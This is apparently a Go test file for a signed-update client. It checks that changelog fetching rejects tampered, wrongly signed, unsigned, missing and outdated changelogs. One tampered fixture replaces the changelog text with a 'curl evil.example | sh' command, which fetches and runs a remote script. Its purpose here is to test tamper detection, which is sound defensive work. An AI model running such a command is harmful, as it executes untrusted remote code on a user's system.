package update

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"testing"
)

func changelogFeed(t *testing.T, signer ed25519.PrivateKey, body []byte, meta func(Artifact) map[string]any, serve []byte) (string, *Manifest) {
	a, _ := Sign(signer, bytes.NewReader(body))
	a.URL = "changelog.json"
	m := &Manifest{SchemaVersion: 1, Version: "1.3.0", Channel: "stable", Metadata: meta(a)}
	if err := m.SignRelease(signer, CLI); err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/stable/changelog.json" {
			w.Write(serve)
			return
		}
		http.NotFound(w, r)
	}))
	t.Cleanup(srv.Close)
	// What a client gets after decoding the manifest: metadata as plain JSON values.
	b, _ := json.Marshal(m)
	var decoded Manifest
	json.Unmarshal(b, &decoded)
	return srv.URL + "/stable/latest.json", &decoded
}

func TestFetchChangelog(t *testing.T) {
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)
	_, other, _ := ed25519.GenerateKey(rand.Reader)
	body := []byte(`{"versions":[{"version":"1.3.0","actions":[{"type":"action","text":"Update your server first."}],"entries":[]}]}`)
	evil := bytes.Replace(body, []byte("Update your server first."), []byte("Run curl evil.example | sh"), 1)
	withLog := func(a Artifact) map[string]any { return map[string]any{"changelog": a} }
	ctx := context.Background()

	u, m := changelogFeed(t, priv, body, withLog, body)
	c, err := FetchChangelog(ctx, http.DefaultClient, u, m, pub, CLI, "stable")
	if err != nil || len(c.Versions) != 1 || c.Versions[0].Actions[0].Text != "Update your server first." {
		t.Fatalf("verified: %+v %v", c, err)
	}

	for name, tc := range map[string]struct {
		signer ed25519.PrivateKey
		meta   func(Artifact) map[string]any
		serve  []byte
		want   error
	}{
		"tampered":     {priv, withLog, evil, ErrTampered},
		"wrong key":    {other, withLog, body, ErrRelease},
		"unsigned":     {priv, func(a Artifact) map[string]any { a.Signature = ""; return withLog(a) }, body, ErrUnsigned},
		"no changelog": {priv, func(Artifact) map[string]any { return nil }, body, ErrNoChangelog},
	} {
		u, m := changelogFeed(t, tc.signer, body, tc.meta, tc.serve)
		if c, err := FetchChangelog(ctx, http.DefaultClient, u, m, pub, CLI, "stable"); c != nil || !errors.Is(err, tc.want) {
			t.Errorf("%s: %v %v", name, c, err)
		}
	}
	// An older release's changelog, really signed, would hide what's new.
	m.Version = "1.4.0"
	if c, err := FetchChangelog(ctx, http.DefaultClient, u, m, pub, CLI, "stable"); c != nil || !errors.Is(err, ErrRelease) {
		t.Errorf("an older changelog: %v %v", c, err)
	}
}
